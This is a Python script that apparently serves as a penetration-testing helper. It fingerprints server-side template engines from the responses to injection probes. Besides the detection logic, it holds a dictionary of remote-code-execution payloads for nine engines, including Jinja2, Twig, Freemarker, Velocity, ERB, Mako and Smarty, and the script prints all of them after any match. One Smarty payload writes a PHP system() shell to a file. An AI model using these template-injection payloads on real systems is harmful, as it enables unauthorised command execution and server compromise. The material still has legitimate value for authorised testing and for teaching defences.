#!/usr/bin/env python3
"""ssti_fingerprint.py - fingerprint a template engine from probe response bodies.

Standalone helper (logic pattern borrowed from payloadcraft's ssti subcommand).

Usage:
  python3 ssti_fingerprint.py --body '<response text>' [--probe "{{7*'7'}}"]
  echo '<response text>' | python3 ssti_fingerprint.py

Prints the matched engine verdict + RCE payload hints. Exit 1 = no engine
matched (negative control: nothing here proves execution by itself).
"""
import argparse
import sys

# distinguishing probes first: {{7*'7'}} -> 7777 = Jinja2, 49 = Twig
ENGINE_PROBES = {
    "Jinja2":     {"{{7*'7'}}": "7777", "{{7*7}}": "49"},
    "Twig":       {"{{7*'7'}}": "49",   "{{7*7}}": "49"},
    "JSP EL":     {"${7*7}": "49", "#{7*7}": "49"},
    "ERB":        {"<%= 7*7 %>": "49"},
    "Velocity":   {"#set($x=7*7)${x}": "49"},
    "Freemarker": {"${7*7}": "49"},
    "Mako":       {"${7*7}": "49"},
    "Smarty":     {"{7*7}": "49"},
    "Pebble":     {"{{7*7}}": "49"},
}

RCE_HINTS = {
    "Jinja2":     "{{ ''.__class__.__mro__[1].__subclasses__() }} -> find subprocess.Popen; then popen('id').communicate()[0]",
    "Twig":       "{{ ['id']|map('system')|join }} or {{ ['id']|filter('system') }}",
    "JSP EL":     "#{Runtime.getRuntime().exec('id')} (SpEL: T(java.lang.Runtime).getRuntime().exec('id'))",
    "ERB":        "<%= `id` %> or <%= IO.popen('id').read %>",
    "Velocity":   "#set($rt=$x.class.forName('java.lang.Runtime')) #set($e=$rt.getRuntime().exec('id'))",
    "Freemarker": "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
    "Mako":       "${__import__('os').popen('id').read()}",
    "Smarty":     "{Smarty_Internal_Write_File::writeFile($x,'<?php system(\"id\"); ?>',self::instance())}",
    "Pebble":     "{{ class.forName('java.lang.Runtime').getMethod('exec',...) }}",
}


def fingerprint(body: str, sent: str = None):
    """Return list of (engine, probe, expected) matches for the given body."""
    matches = []
    for name, probes in ENGINE_PROBES.items():
        for probe, expect in probes.items():
            if sent and probe != sent:
                continue
            if expect in body:
                matches.append((name, probe, expect))
    return matches


def main():
    ap = argparse.ArgumentParser(description="Fingerprint template engine from SSTI probe response")
    ap.add_argument("--body", help="probe response body text (or pipe via stdin)")
    ap.add_argument("--probe", help="restrict to a specific probe you sent")
    args = ap.parse_args()

    body = args.body if args.body is not None else sys.stdin.read()
    if not body:
        print("[-] no response body given (use --body or stdin)", file=sys.stderr)
        return 1

    matches = fingerprint(body, args.probe)
    if not matches:
        print("[-] no engine matched; check for encoded output, WAF rewriting, or static echo")
        return 1

    for name, probe, expect in matches:
        print(f"[+] {name}: probe {probe!r} output {expect!r} found in response")
    if len(set(m[0] for m in matches)) > 1:
        print("[!] Ambiguous - send {{7*'7'}}: 7777 = Jinja2, 49 = Twig")
    print("[!] Static echo is not proof of execution: negative control {{8*7}} must show 56")
    for engine, hint in RCE_HINTS.items():
        print(f"[i] {engine} RCE: {hint}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
